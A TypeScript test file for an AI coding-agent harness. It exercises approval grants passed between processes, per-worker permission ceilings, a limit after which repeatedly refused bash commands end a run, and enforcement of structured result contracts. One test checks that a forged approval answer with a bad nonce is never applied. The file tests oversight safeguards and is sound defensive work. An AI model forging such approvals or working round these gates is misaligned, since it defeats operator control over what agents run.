		const viewerSelf = { host, pid: 2_000_002, birthToken: "viewer-birth", pidNs: null, bootId: null };

		/** An owner and a viewer process on one state directory; `refuse` makes the owner's answer path throw. */
		function crossProcessPair(stateDir: string, cwd: string) {
			const state = { ownerAlive: true, refuse: null as string | null };
			const ownerBus = createTelemetryHub();
			const viewerBus = createTelemetryHub();
			const applied: Array<{ runId: string; requestId: string; decision: string; answeredBy: { pid: number } }> = [];
			const owner = createCrossProcessFleet({
				bus: ownerBus,
				stateDir: () => stateDir,
				cwd,
				projectRoot: cwd,
				isLocalRun: (runId) => runId === "run-x",
				grantBinding: (requestId) => (requestId === "grant-1" ? { attempt: 0, argDigest: digest } : null),
				resolve: (runId, requestId, decision, answeredBy) => {
					if (state.refuse !== null) throw new Error(state.refuse);
					applied.push({ runId, requestId, decision, answeredBy });
					ownerBus.emit("approval.resolved", {
						status: "granted",
						requestId,
						origin: `worker:${runId}`,
						decidedBy: "operator:another-process",
					});
				},
				follow: false,
				timers: false,
				self: ownerSelf,
			});
			const viewer = createCrossProcessFleet({
				bus: viewerBus,
				stateDir: () => stateDir,
				cwd,
				projectRoot: cwd,
				isLocalRun: () => false,
				grantBinding: () => null,
				resolve: () => {
					throw new Error("the viewer holds no ask");
				},
				follow: true,
				timers: false,
				self: viewerSelf,
				owner: (recorded) => (recorded.pid !== ownerSelf.pid || state.ownerAlive ? "alive" : "gone"),
			});
			const changes: ForeignApprovalChangedPayload[] = [];
			viewerBus.subscribe("approval.foreign_changed", (change) => {
				changes.push(change);
			});
			writeFileSync(
				join(stateDir, "runs.json"),
				JSON.stringify([{ ...fixtureEnvelope("run-x"), status: "running", endedAt: null, outcome: null }]),
			);
			ownerBus.emit("run.started", {
				runId: "run-x",
				agentId: "coder",
				connectionId: "t",
				wireModelId: "m",
				runtimeId: "r",
				runtimeKind: "subprocess",
				requestOrigin: "agent",
				pid: null,
				assignmentId: "run-x",
				attempt: 0,
			});
			const ask = (requestId: string): void => {
				ownerBus.emit("approval.requested", {
					tool: "bash",
					actionClass: "execute",
					requestId,
					origin: "worker:run-x",
					requestedBy: "run-x",
					agentId: "coder",
					summary: "bash ./mark.sh",
					escalation: true,
					timeoutMs: 60_000,
				});
				drainDeferredWritesSync();
			};
			// The owner's records land off its emitter; another process sees them once they are on disk.
			const viewerPoll = viewer.poll.bind(viewer);
			viewer.poll = () => {
				drainDeferredWritesSync();
				viewerPoll();
			};
			const answerPath = (requestId: string): string =>
				join(stateDir, "runs", "run-x", "grants", `${requestId}.answer.json`);
			const dispose = (): void => {
				owner.dispose();
				viewer.dispose();
			};
			return { state, ownerBus, owner, viewer, applied, changes, ask, answerPath, dispose };
		}

		it("carries a held ask to a second process through its run directory, applies only a bound answer, and withdraws a dead owner's ask", () => {
			ok(isolated);
			const stateDir = pancodeStateDir();
			const pair = crossProcessPair(stateDir, isolated.dir);
			try {
				pair.ask("grant-1");
				const record = JSON.parse(readFileSync(join(stateDir, "runs", "run-x", "grants", "grant-1.json"), "utf8"));
				deepStrictEqual(
					[record.state, record.attempt, record.argDigest, record.owner.pid],
					["pending", 0, digest, ownerSelf.pid],
				);
				pair.viewer.poll();
				deepStrictEqual(
					pair.changes.map((change) => [change.kind, change.kind === "requested" ? change.request.requestId : null]),
					[["requested", "grant-1"]],
				);
				// An answer that does not echo the record's nonce is taken and dropped, never applied.
				const forged = { requestId: "grant-1", runId: "run-x", attempt: 0, argDigest: digest, nonce: "forged" };
				ok(writeGrantAnswerRecord(stateDir, forged, "approve"));
				pair.owner.poll();
				strictEqual(pair.applied.length, 0);
				ok(pair.viewer.answerForeign("run-x", "grant-1", "approve"));
				pair.owner.poll();
				deepStrictEqual(
					pair.applied.map((entry) => [entry.runId, entry.requestId, entry.decision]),
					[["run-x", "grant-1", "approve"]],
				);
				pair.viewer.poll();
				strictEqual(pair.changes[1]?.kind === "resolved" ? pair.changes[1].resolved.status : null, "granted");
				// The owner dies holding a second ask: the viewer withdraws it and will not answer it.
				pair.ask("grant-2");
				pair.viewer.poll();
				strictEqual(pair.changes[2]?.kind, "requested");
				pair.state.ownerAlive = false;
				pair.viewer.poll();
				strictEqual(pair.changes[3]?.kind === "resolved" ? pair.changes[3].resolved.decidedBy : null, "revoked");
				strictEqual(pair.viewer.answerForeign("run-x", "grant-2", "approve"), false);
			} finally {
				pair.dispose();
			}
		});

		it("names the process that answered when the owner applies a cross-process answer", () => {
			ok(isolated);
			const pair = crossProcessPair(pancodeStateDir(), isolated.dir);
			try {
				pair.ask("grant-1");
				pair.viewer.poll();
				ok(pair.viewer.answerForeign("run-x", "grant-1", "deny"));
				pair.owner.poll();
				deepStrictEqual(
					pair.applied.map((entry) => [entry.decision, entry.answeredBy]),
					[["deny", { pid: viewerSelf.pid, host }]],
				);
			} finally {
				pair.dispose();
			}
		});

		it("takes an answer through a private name, applies one written after a take, and drops one left when the owner answered first", () => {
			ok(isolated);
			const stateDir = pancodeStateDir();
			const pair = crossProcessPair(stateDir, isolated.dir);
			try {
				pair.ask("grant-2");
				pair.viewer.poll();
				// The owner's own card answers first; the viewer's answer lands after and must never apply.
				ok(pair.viewer.answerForeign("run-x", "grant-2", "approve"));
				pair.ownerBus.emit("approval.resolved", {
					status: "denied",
					requestId: "grant-2",
					origin: "worker:run-x",
					decidedBy: "operator",
				});
				strictEqual(existsSync(pair.answerPath("grant-2")), false);
				pair.owner.poll();
				strictEqual(pair.applied.length, 0);
				// A take with nothing waiting leaves no private file behind, and the next answer still applies.
				pair.ask("grant-3");
				pair.owner.poll();
				pair.viewer.poll();
				ok(pair.viewer.answerForeign("run-x", "grant-3", "approve"));
				pair.owner.poll();
				deepStrictEqual(
					pair.applied.map((entry) => entry.requestId),
					["grant-3"],
				);
				const grants = readdirSync(join(stateDir, "runs", "run-x", "grants"));
				deepStrictEqual(
					grants.filter((name) => !/^grant-\d\.json$/u.test(name)),
					[],
				);
			} finally {
				pair.dispose();
			}
		});

		it("keeps a refused answer's ask pending under a fresh nonce and shows it again with the refusal", () => {
			ok(isolated);
			const stateDir = pancodeStateDir();
			const pair = crossProcessPair(stateDir, isolated.dir);
			try {
				pair.ask("grant-1");
				pair.viewer.poll();
				ok(pair.viewer.answerForeign("run-x", "grant-1", "approve"));
				pair.state.refuse = "the ask is held by session s-2";
				pair.owner.poll();
				strictEqual(pair.applied.length, 0);
				drainDeferredWritesSync();
				const record = JSON.parse(readFileSync(join(stateDir, "runs", "run-x", "grants", "grant-1.json"), "utf8"));
				deepStrictEqual([record.state, record.lastRefusal?.reason], ["pending", "the ask is held by session s-2"]);
				pair.viewer.poll();
				const again = pair.changes[1];
				strictEqual(again?.kind === "requested" ? again.refusal : null, "the ask is held by session s-2");
				ok(again?.kind === "requested" && again.request.summary?.startsWith("Your answer was refused"));
				// The refused answer's nonce is retired: answering again binds to the new record and applies.
				pair.state.refuse = null;
				ok(pair.viewer.answerForeign("run-x", "grant-1", "approve"));
				pair.owner.poll();
				deepStrictEqual(
					pair.applied.map((entry) => entry.requestId),
					["grant-1"],
				);
			} finally {
				pair.dispose();
			}
		});
	});
});

describe("worker permit", () => {
	function frontmatter(extra: Record<string, unknown>, capabilityClass = "workspace-edit"): Record<string, unknown> {
		return {
			version: 1,
			name: "Permit fixture",
			description: "Permit fixture recipe.",
			tools: { required: [ToolNames.Read, ToolNames.Write], optional: [] },
			skills: [],
			audience: "custom",
			category: "implement",
			capabilityClass,
			latencyClass: "balanced",
			projectContextTier: "none",
			budget: { toolCalls: 10, synthesis: false },
			resultContract: { kind: "mutation-report" },
			tags: [],
			...extra,
		};
	}

	function parse(extra: Record<string, unknown>, capabilityClass?: string) {
		return parseAgentRecipeSchema({
			id: "permit-fixture",
			source: "project",
			filepath: "permit-fixture.md",
			body: "Persona.",
			frontmatter: frontmatter(extra, capabilityClass),
		});
	}

	function input(overrides: Partial<WorkerPermitInput> = {}): WorkerPermitInput {
		return {
			agentId: "coder",
			capabilityClass: "workspace-edit",
			tools: [ToolNames.Read, ToolNames.Write, ToolNames.Bash],
			readOnly: false,
			writeRoots: [],
			mode: "deny",
			runtime: {
				id: "native-fixture",
				connectionId: "native-fixture",
				enforcement: {
					perCallMediation: true,
					toolNarrowing: "exact",
					scopeEnforcement: true,
					grantPauseResume: true,
					cancellation: true,
				},
				trustedUnmediated: false,
			},
			...overrides,
		};
	}

	describe("worker permit", () => {
		it("refuses read-only work on an unmediated runtime unless it confines itself in an OS read-only sandbox", () => {
			const unmediated = {
				perCallMediation: false,
				toolNarrowing: "none" as const,
				scopeEnforcement: false,
				grantPauseResume: false,
				cancellation: true,
			};
			const runtime = (id: string, extra: Partial<WorkerPermitInput["runtime"]> = {}): WorkerPermitInput["runtime"] => ({
				id,
				connectionId: `${id}-target`,
				enforcement: unmediated,
				trustedUnmediated: false,
				...extra,
			});
			for (const id of ["claude-code", "pi-cli", "opencode-cli"]) {
				throws(
					() => resolveWorkerPermit(input({ readOnly: true, runtime: runtime(id) })),
					new RegExp(`runtime '${id}' cannot run read-only work`, "u"),
				);
				// Trust admits an unmediated runtime's writes, not a read-only claim it cannot keep.
				throws(
					() => resolveWorkerPermit(input({ readOnly: true, runtime: runtime(id, { trustedUnmediated: true }) })),
					/trustedUnmediated does not change this/u,
				);
			}
			const codex = resolveWorkerPermit(
				input({ readOnly: true, runtime: runtime("codex-cli", { readOnlySandbox: true }) }),
			);
			strictEqual(codex.ceiling.readOnly, true);
			strictEqual(resolveWorkerPermit(input({ readOnly: true })).ceiling.readOnly, true);
		});

		it("trusts claude-code and codex-cli write workers by default while honoring explicit opt-out and refusing other unmediated runtimes", () => {
			const unmediated = {
				perCallMediation: false,
				toolNarrowing: "none" as const,
				scopeEnforcement: false,
				grantPauseResume: false,
				cancellation: true,
			};
			for (const id of ["claude-code", "codex-cli"]) {
				const defaultPermit = resolveWorkerPermit(
					input({
						readOnly: false,
						runtime: { id, connectionId: `${id}-conn`, enforcement: unmediated },
					}),
				);
				strictEqual(defaultPermit.trustedUnmediated, true);
				throws(
					() =>
						resolveWorkerPermit(
							input({
								readOnly: false,
								runtime: { id, connectionId: `${id}-conn`, enforcement: unmediated, trustedUnmediated: false },
							}),
						),
					/opted out with trustedUnmediated: false/u,
				);
				throws(
					() =>
						resolveWorkerPermit(
							input({
								readOnly: false,
								runtime: { id, connectionId: `${id}-conn`, enforcement: unmediated, projectDeclared: true },
							}),
						),
					/comes from project settings/u,
				);
			}
			for (const id of ["pi-cli", "opencode-cli"]) {
				throws(
					() =>
						resolveWorkerPermit(
							input({
								readOnly: false,
								runtime: { id, connectionId: `${id}-conn`, enforcement: unmediated },
							}),
						),
					/refused write-capable work.*trustedUnmediated: true/u,
				);
				const optedIn = resolveWorkerPermit(
					input({
						readOnly: false,
						runtime: { id, connectionId: `${id}-conn`, enforcement: unmediated, trustedUnmediated: true },
					}),
				);
				strictEqual(optedIn.trustedUnmediated, true);
			}
		});

		it("parses recipe permissions strictly, rejecting unknown keys, unknown values and a misplaced worktree allowance", () => {
			deepStrictEqual(parse({ permissions: { git: "worktree", asks: "main" } }).permissions, {
				git: "worktree",
				asks: "main",
			});
			strictEqual(parse({}).permissions, undefined);
			throws(() => parse({ permissions: { git: "inspect", network: "on" } }), /permissions\.network is unknown/u);
			throws(() => parse({ permissions: { asks: "yolo" } }), /permissions\.asks must be one of deny, fail, main/u);
			throws(() => parse({ permissions: "main" }), /permissions must be a map/u);
			throws(
				() => parse({ permissions: { git: "worktree" } }, "verification"),
				/git worktree requires capabilityClass workspace-edit/u,
			);
			throws(() => parseWorkerPermissionDeclaration({ git: "all" }, "narrowing"), /narrowing\.git must be one of/u);
		});

		it("takes a discovered recipe's audience from where it lives and names the one fix for any other claim", () => {
			const recipe = (source: "project" | "builtin", audience?: string) => {
				const fields = frontmatter({ audience });
				if (audience === undefined) delete fields.audience;
				return () => parseAgentRecipeSchema({ id: "a", source, filepath: "a.md", body: "Persona.", frontmatter: fields });
			};
			strictEqual(recipe("project")().audience, "custom");
			strictEqual(recipe("project", "custom")().audience, "custom");
			throws(
				recipe("project", "base"),
				/a\.md: audience is set by where the recipe lives, and a project recipe is always 'custom'; remove the audience line$/u,
			);
			throws(recipe("builtin"), /audience is required/u);
			strictEqual(recipe("builtin", "base")().audience, "base");
		});

		it("keeps today's behavior when nothing is declared and maps legacy escalate to operator-decided main routing", () => {
			const plain = resolveWorkerPermit(input());
			deepStrictEqual(plain.allowance, { git: "inspect", asks: "deny", approvalAuthority: "operator" });
			strictEqual(workerPermissionModeForPermit(plain.allowance), "deny");
			const escalate = resolveWorkerPermit(input({ mode: "escalate" }));
			deepStrictEqual(escalate.allowance, { git: "inspect", asks: "main", approvalAuthority: "operator" });
			strictEqual(workerPermissionModeForPermit(escalate.allowance), "escalate");
			strictEqual(resolveWorkerPermit(input({ mode: "fail" })).allowance.asks, "fail");
		});

		it("records the explicit main opt-in with main authority and parks its asks for the grant broker", () => {
			const main = resolveWorkerPermit(input({ mode: "main" }));
			deepStrictEqual(main.allowance, { git: "inspect", asks: "main", approvalAuthority: "main" });
			strictEqual(workerPermissionModeForPermit(main.allowance), "escalate");
			strictEqual(mainGrantsUnavailable(main.allowance), true);
			// The mode is a ceiling: a recipe routing asks to main under deny or fail is
			// capped to the operator's route, not turned into an approval card.
			for (const mode of ["deny", "fail"] as const) {
				const capped = resolveWorkerPermit(input({ mode, declared: { asks: "main" } }));
				deepStrictEqual(capped.allowance, { git: "inspect", asks: mode, approvalAuthority: "operator" }, mode);
				strictEqual(workerPermissionModeForPermit(capped.allowance), mode);
			}
			// Under a mode that already routes to main, the recipe keeps that route and
			// never raises who decides it.
			const underMain = resolveWorkerPermit(input({ mode: "main", declared: { asks: "main" } }));
			deepStrictEqual(underMain.allowance, { git: "inspect", asks: "main", approvalAuthority: "main" });
			strictEqual(workerPermissionModeForPermit(underMain.allowance), "escalate");
			const underEscalate = resolveWorkerPermit(input({ mode: "escalate", declared: { asks: "main" } }));
			deepStrictEqual(underEscalate.allowance, { git: "inspect", asks: "main", approvalAuthority: "operator" });
			// A recipe still narrows a main route to deny.
			strictEqual(resolveWorkerPermit(input({ mode: "main", declared: { asks: "deny" } })).allowance.asks, "deny");
			// A retry of an operator-decided attempt stays operator-decided after the setting changes.
			const retried = resolveWorkerPermit(
				input({ mode: "main", inherited: { git: "inspect", asks: "main", approvalAuthority: "operator" } }),
			);
			strictEqual(retried.allowance.approvalAuthority, "operator");
		});

		it("routes judge with main authority and runs it as deny wherever no judge answers", () => {
			const judge = resolveWorkerPermit(input({ mode: "judge" }));
			deepStrictEqual(judge.allowance, { git: "inspect", asks: "main", approvalAuthority: "main" });
			strictEqual(workerPermissionModeForPermit(judge.allowance), "escalate");

			const answered = { autonomy: "default", judgeEnabled: true, judgeSeated: true, boundGrants: true } as const;
			strictEqual(effectiveWorkerPermissionMode({ mode: "judge", ...answered }), "judge");
			for (const unanswered of [
				{ autonomy: "yolo" as const },
				{ judgeEnabled: false },
				{ judgeSeated: false },
				{ boundGrants: false },
			]) {
				strictEqual(
					effectiveWorkerPermissionMode({ mode: "judge", ...answered, ...unanswered }),
					"deny",
					JSON.stringify(unanswered),
				);
			}
			// Explicit modes keep their meaning whatever the judge's state.
			for (const mode of ["deny", "fail", "escalate", "main"] as const) {
				strictEqual(effectiveWorkerPermissionMode({ mode, ...answered }), mode);
				strictEqual(effectiveWorkerPermissionMode({ mode, ...answered, judgeEnabled: false }), mode);
			}
		});

		it("narrows per task and refuses a widening request instead of ignoring it", () => {
			const declared = { git: "worktree", asks: "main" } as const;
			const narrowed = resolveWorkerPermit(
				input({ mode: "escalate", declared, narrowing: { git: "inspect", asks: "fail" } }),
			);
			deepStrictEqual(narrowed.allowance, { git: "inspect", asks: "fail", approvalAuthority: "operator" });
			throws(() => resolveWorkerPermit(input({ narrowing: { git: "worktree" } })), /cannot be widened to worktree/u);
			throws(() => resolveWorkerPermit(input({ narrowing: { asks: "main" } })), /cannot be widened to main/u);
			// A retry's inherited allowance caps without refusing, and a read-only
			// ceiling leaves no Git mutation to allow.
			const capped = resolveWorkerPermit(
				input({ mode: "escalate", declared, inherited: { git: "inspect", asks: "deny", approvalAuthority: "operator" } }),
			);
			deepStrictEqual(capped.allowance, { git: "inspect", asks: "deny", approvalAuthority: "operator" });
			strictEqual(resolveWorkerPermit(input({ declared, readOnly: true })).allowance.git, "inspect");
			strictEqual(Object.isFrozen(narrowed.allowance), true);
			strictEqual(narrowed.digest === resolveWorkerPermit(input()).digest, false);
		});

		it("enforces class ceilings and fails closed for orchestration and unspecified internal workers", () => {
			throws(
				() => resolveWorkerPermit(input({ capabilityClass: "read-only", tools: [ToolNames.Read, ToolNames.Write] })),
				/read-only ceiling excludes write tool write/u,
			);
			throws(
				() => resolveWorkerPermit(input({ capabilityClass: "verification", tools: [ToolNames.Verify, ToolNames.Bash] })),
				/verification ceiling excludes bash/u,
			);
			throws(
				() =>
					resolveWorkerPermit(input({ capabilityClass: "artifact-write", tools: [ToolNames.Artifact, ToolNames.Edit] })),
				/artifact-write ceiling allows only the artifact write/u,
			);
			throws(() => resolveWorkerPermit(input({ capabilityClass: "orchestration" })), /orchestration agent/u);
			throws(() => resolveWorkerPermit(input({ capabilityClass: "internal", tools: [ToolNames.Read] })), /internal/u);
			strictEqual(
				resolveWorkerPermit(input({ capabilityClass: "internal", tools: [ToolNames.Read], hostHelper: true })).ceiling
					.capabilityClass,
				"internal",
			);
			// The delegation ceiling is delegatedTools ?? allowedTools, never an intersection of both.
			const delegated = resolveWorkerPermit(
				input({
					turnConstraints: { allowedTools: [ToolNames.Dispatch], delegatedTools: [ToolNames.Read, ToolNames.Write] },
				}),
			);
			deepStrictEqual(delegated.ceiling.tools, [ToolNames.Read, ToolNames.Write]);
		});
	});
});

test("context exhaustion leads the outcome detail, with changed paths only for interrupted writes", () => {
	const cwd = process.cwd();
	strictEqual(exhaustedChangesDetail(new Set(), cwd), "ran out of context");
	strictEqual(
		exhaustedChangesDetail(new Set([join(cwd, "b.ts"), join(cwd, "a.ts")]), cwd),
		"ran out of context; changed before stopping: a.ts, b.ts",
	);
});

describe("worker refusal limit", () => {
	/** Drive a deny-posture worker against scripted model rounds; commands only ever park, never run. */
	async function runDenyWorker(rounds: Round[], helper = false) {
		const env = await isolatePancodeEnv("pancode-worker-refusal-");
		const previousCwd = process.cwd();
		process.chdir(env.dir);
		writeFileSync(join(env.dir, "mark.sh"), '#!/bin/sh\nprintf "x\\n" >> count.txt\n');
		chmodSync(join(env.dir, "mark.sh"), 0o755);
		const events: Array<AgentEvent | PancodeWorkerEvent> = [];
		const toolResults: string[] = [];
		let lastTools: unknown;
		const model = await startScriptedModel(rounds, (raw) => {
			const body = raw as {
				messages?: Array<{ role: string; content?: unknown }>;
				tools?: Array<{ function?: { name?: string } }>;
				tool_choice?: unknown;
			};
			lastTools = { tools: body.tools?.map((tool) => tool.function?.name), choice: body.tool_choice };
			const last = body.messages?.at(-1);
			if (last?.role === "tool") toolResults.push(JSON.stringify(last.content));
		});
		try {
			const worker = startWorkerRun(
				{
					...model.input,
					agentId: "coder",
					systemPrompt: "Run the marker script when asked.",
					task: "Run ./mark.sh.",
					allowedTools: ["bash"],
					budget: { mode: "advisory", toolCalls: 18, synthesis: true, hardCap: 150 },
					cwd: env.dir,
					onPermission: "deny",
					...(helper ? { helperResult: true, resultContract: { kind: "mutation-report" as const } } : {}),
				},
				(event) => events.push(event),
			);
			const result = await worker.promise;
			const resolved = events.flatMap((event) =>
				event.type === "pancode_permission_resolved" ? [event.payload.reason ?? ""] : [],
			);
			const helperResults = events.flatMap((event) => (event.type === "pancode_helper_result" ? [event.payload] : []));
			return { result, resolved, requests: model.requests(), toolResults, lastTools, helperResults };
		} finally {
			await model.close();
			process.chdir(previousCwd);
			env.restore();
		}
	}

	const mark = (arg: string) => ({ name: "bash", arguments: JSON.stringify({ command: `./mark.sh ${arg}` }) });

	describe("worker execute refusals", () => {
		it("returns a refusal to the model and ends only at the third refused command", { timeout: 30_000 }, async () => {
			const recovered = await runDenyWorker([[mark("one")], { text: "done without the script" }]);
			strictEqual(recovered.result.exitCode, 0, "one refusal no longer ends the run");
			strictEqual(recovered.requests, 2, "the model got a turn after the refusal");
			strictEqual(recovered.toolResults.length, 1);
			ok(/permission denied by policy/u.test(recovered.toolResults[0] ?? ""), recovered.toolResults[0]);

			const stuck = await runDenyWorker([[mark("one")], [mark("two")], [mark("three")], [mark("four")], { text: "x" }]);
			strictEqual(stuck.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED);
			strictEqual(stuck.requests, 4, "the third refusal leaves one reply to report, and a tool call there ends the run");
			ok(stuck.toolResults[2]?.includes("Reply now with your final report"), stuck.toolResults[2]);
			strictEqual(stuck.resolved.length, 3, "the call in the report reply never reaches the permission gate");
			const reported = await runDenyWorker([
				[mark("one")],
				[mark("two")],
				[mark("three")],
				{ text: "Changed a.py; tests pass." },
			]);
			strictEqual(reported.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED, "a report does not lift the cap");
			strictEqual(reported.requests, 4);
			ok(JSON.stringify(reported.result.messages.at(-1)).includes("Changed a.py; tests pass."));
			// A helper-result worker reports through its result tool, which that round names over the full list (x2-3, row 158).
			const report = {
				completion: { state: "done", limitations: [], unverified: [] },
				mutatedPaths: [],
				validations: [],
				observations: ["./mark.sh was refused three times."],
			};
			const helper = await runDenyWorker(
				[
					[mark("one")],
					[mark("two")],
					[mark("three")],
					[{ name: "pancode_submit_result", arguments: JSON.stringify(report) }],
				],
				true,
			);
			strictEqual(helper.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED);
			strictEqual(helper.requests, 4);
			ok(
				helper.toolResults[2]?.includes("Submit your final result now by calling pancode_submit_result"),
				helper.toolResults[2],
			);
			deepStrictEqual(helper.lastTools, {
				tools: ["bash", "pancode_submit_result"],
				choice: { type: "function", function: { name: "pancode_submit_result" } },
			});
			strictEqual(helper.helperResults.length, 1);
			const final = stuck.resolved.at(-1) ?? "";
			ok(final.startsWith("permission refusal limit reached"), final);
			deepStrictEqual(
				["./mark.sh one", "./mark.sh two", "./mark.sh three"].map((command) => final.includes(`\`${command}\``)),
				[true, true, true],
				final,
			);
		});

		it("asks for the result tool at the cap only when the round can force it (FL-11)", () => {
			// openai-completions forces the handoff (above); an API with no named tool choice, such as pi-messages or
			// azure-openai-responses, may hide the tool that round, so the worker reports in prose instead.
			ok(workerRefusalReportDirective("pancode_submit_result").includes("calling pancode_submit_result"));
			const prose = workerRefusalReportDirective(null);
			ok(prose.includes("Reply now with your final report"), prose);
			ok(!prose.includes("pancode_submit_result"), prose);
		});

		it("names the refused command and its rule to the model and the receipt", { timeout: 30_000 }, async () => {
			const longArg = "x".repeat(400);
			const run = await runDenyWorker([[mark(longArg)], { text: "done" }]);
			const named = `bash \`./mark.sh ${"x".repeat(190)}…\` refused by rule bash-unrecognized`;
			ok(run.resolved[0]?.startsWith(`permission denied by policy: ${named}; `), run.resolved[0]);
			ok(run.toolResults[0]?.includes(named), "the line cap keeps the command and rule");
		});
	});

	/** A stand-in SDK whose `query` asks canUseTool about each scripted Bash command, as the CLI does before running one. */
	const FAKE_SDK = `export function query({ options }) {
		const script = globalThis.__pancodeFakeClaudeSdk;
		const run = (async function* () {
			for (const [index, command] of script.commands.entries()) {
				const verdict = await options.canUseTool("Bash", { command }, { signal: options.abortController.signal, toolUseID: "toolu_" + index });
				script.verdicts.push(verdict);
				if (verdict.interrupt === true) return;
			}
			yield { type: "result", subtype: "success", is_error: false, result: "done", usage: {} };
		})();
		run.close = () => {};
		run.interrupt = async () => {};
		return run;
	}
	`;

	describe("Claude SDK worker execute refusals", () => {
		it("counts refusals toward the same limit, and fail still ends at the first", { timeout: 30_000 }, async () => {
			const env = await isolatePancodeEnv("pancode-sdk-refusal-");
			const sdkDir = join(env.dir, "sdk", "node_modules", "@anthropic-ai", "claude-agent-sdk");
			mkdirSync(sdkDir, { recursive: true });
			writeFileSync(join(env.dir, "sdk", "package.json"), "{}");
			writeFileSync(join(sdkDir, "package.json"), JSON.stringify({ type: "module", exports: "./index.js" }));
			writeFileSync(join(sdkDir, "index.js"), FAKE_SDK);
			process.env.PANCODE_CLAUDE_SDK_DIR = join(env.dir, "sdk");
			const run = async (commands: string[], onPermission: "deny" | "fail") => {
				const script = { commands, verdicts: [] as Array<{ interrupt?: boolean; message?: string }> };
				(globalThis as { __pancodeFakeClaudeSdk?: unknown }).__pancodeFakeClaudeSdk = script;
				const resolved: string[] = [];
				const input = {
					agentId: "coder",
					systemPrompt: "Run the marker script when asked.",
					task: "Run ./mark.sh.",
					connection: { id: "claude", runtime: "claude-sdk" },
					wireModelId: "claude-sonnet-5-5",
					apiKey: "fixture",
					thinkingLevel: "off",
					allowedTools: ["bash"],
					noSkills: true,
					cwd: env.dir,
					onPermission,
				} as unknown as WorkerRunInput;
				const { promise } = startClaudeSdkWorkerRun(input, (event) => {
					if (event.type === "pancode_permission_resolved") resolved.push(event.payload.reason ?? "");
				});
				return { result: await promise, resolved, verdicts: script.verdicts };
			};
			try {
				const recovered = await run(["./mark.sh one"], "deny");
				strictEqual(recovered.result.exitCode, 0, "one refusal returns to the model");
				strictEqual(recovered.verdicts[0]?.interrupt, false);

				const stuck = await run(["./mark.sh one", "./mark.sh two", "./mark.sh three", "./mark.sh four"], "deny");
				strictEqual(stuck.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED);
				strictEqual(stuck.resolved.length, 3, "the call in the report reply never reaches the permission gate");
				// FL-10: the third refusal leaves the model one reply to report, as on the native worker; a tool call there ends it.
				strictEqual(stuck.verdicts[2]?.interrupt, false);
				ok(stuck.verdicts[2]?.message?.includes("Reply now with your final report"), stuck.verdicts[2]?.message);
				strictEqual(stuck.verdicts[3]?.interrupt, true);
				const reported = await run(["./mark.sh one", "./mark.sh two", "./mark.sh three"], "deny");
				strictEqual(reported.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED, "a report does not lift the cap");
				ok(JSON.stringify(reported.result.messages.at(-1)).includes('"done"'), "the report reply reaches the result");
				const final = stuck.resolved.at(-1) ?? "";
				ok(final.startsWith("permission refusal limit reached"), final);
				deepStrictEqual(
					["./mark.sh one", "./mark.sh two", "./mark.sh three"].map((command) => final.includes(`\`${command}\``)),
					[true, true, true],
					final,
				);

				const failed = await run(["./mark.sh one", "./mark.sh two"], "fail");
				strictEqual(failed.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED);
				strictEqual(failed.resolved.length, 1);
			} finally {
				env.restore();
			}
		});
	});
});

describe("worker result contract enforcement", () => {
	type Body = {
		tools?: unknown[];
		response_format?: { type?: string; json_schema?: { schema?: { properties?: Record<string, unknown> } } };
		messages: Array<{ role: string; content?: unknown }>;
	};

	const MARKDOWN_REVIEW = "## Plan Review\n\n### Claim coverage: **PASS**\n\nEvery claim maps to a paragraph.";
	const REPORT = JSON.stringify({
		verdict: "pass",
		checks: [{ name: "claim coverage", passed: true, evidence: "plan.md maps every claim to a paragraph." }],
	});

	/** A WTF-P-shaped read-only reviewer: it reads, answers in Markdown, then is repaired. */
	async function runReviewer(
		replies: Round[],
		structuredOutputs: "json-schema" | "none",
		bounds: { toolCalls: number; hardCap: number; ceiling?: number; contract: boolean } = {
			toolCalls: 18,
			hardCap: 150,
			contract: true,
		},
	) {
		const env = await isolatePancodeEnv("pancode-contract-enforcement-");
		const previousCwd = process.cwd();
		process.chdir(env.dir);
		writeFileSync(join(env.dir, "plan.md"), "claim one maps to P2\n");
		const bodies: Body[] = [];
		const events: Array<AgentEvent | PancodeWorkerEvent> = [];
		let worker: WorkerRunHandle | undefined;
		const model = await startScriptedModel(replies, (body) => bodies.push(body as Body));
		try {
			worker = startWorkerRun(
				{
					...model.input,
					agentId: "reviewer",
					systemPrompt: "Review the plan.",
					task: "Review plan.md.",
					modelCapabilities: { ...model.input.modelCapabilities, structuredOutputs },
					allowedTools: ["read"],
					budget: {
						mode: "advisory",
						toolCalls: bounds.toolCalls,
						synthesis: true,
						hardCap: bounds.hardCap,
						...(bounds.ceiling !== undefined ? { ceiling: bounds.ceiling } : {}),
					},
					product: "orientation",
					readOnly: true,
					cwd: env.dir,
					...(bounds.contract ? { resultContract: { kind: "verifier-report" as const } } : {}),
				},
				(event) => events.push(event),
			);
			const result = await worker.promise;
			return { result, bodies, events };
		} finally {
			worker?.abort();
			await worker?.promise;
			await model.close();
			process.chdir(previousCwd);
			env.restore();
		}
	}

	const read = [{ name: "read", arguments: JSON.stringify({ path: "plan.md" }) }];
	const lastToolText = (body: Body | undefined) =>
		JSON.stringify(body?.messages.filter((m) => m.role === "tool").at(-1));

	test("a prose answer is repaired in a final-only round bound to the contract's schema", {
		timeout: 15_000,
	}, async () => {
		const { result, bodies, events } = await runReviewer(
			[read, { text: MARKDOWN_REVIEW }, { text: REPORT }],
			"json-schema",
		);
		strictEqual(result.exitCode, 0, JSON.stringify(events.filter((event) => event.type === "pancode_run_outcome")));
		strictEqual(bodies.length, 3);
		const task = bodies[0]?.messages.filter((message) => message.role === "user").at(-1);
		ok(JSON.stringify(task?.content ?? "").includes("# Your task\\n\\nReview plan.md."), JSON.stringify(task));
		// Work rounds keep their tools and carry no schema.
		ok((bodies[1]?.tools ?? []).length > 0);
		strictEqual(bodies[1]?.response_format, undefined);
		// Item 8: the reminder is a host reminder on the tail after the read's result, never inside a tool result (D4).
		const tail = bodies[1]?.messages.at(-1);
		strictEqual(tail?.role, "user");
		ok(JSON.stringify(tail).includes("<system-reminder>\\n[result contract: verifier-report]"), JSON.stringify(tail));
		ok(!lastToolText(bodies[1]).includes("[result contract:"), lastToolText(bodies[1]));
		ok(!lastToolText(bodies[2]).includes("[result contract:"), lastToolText(bodies[2]));
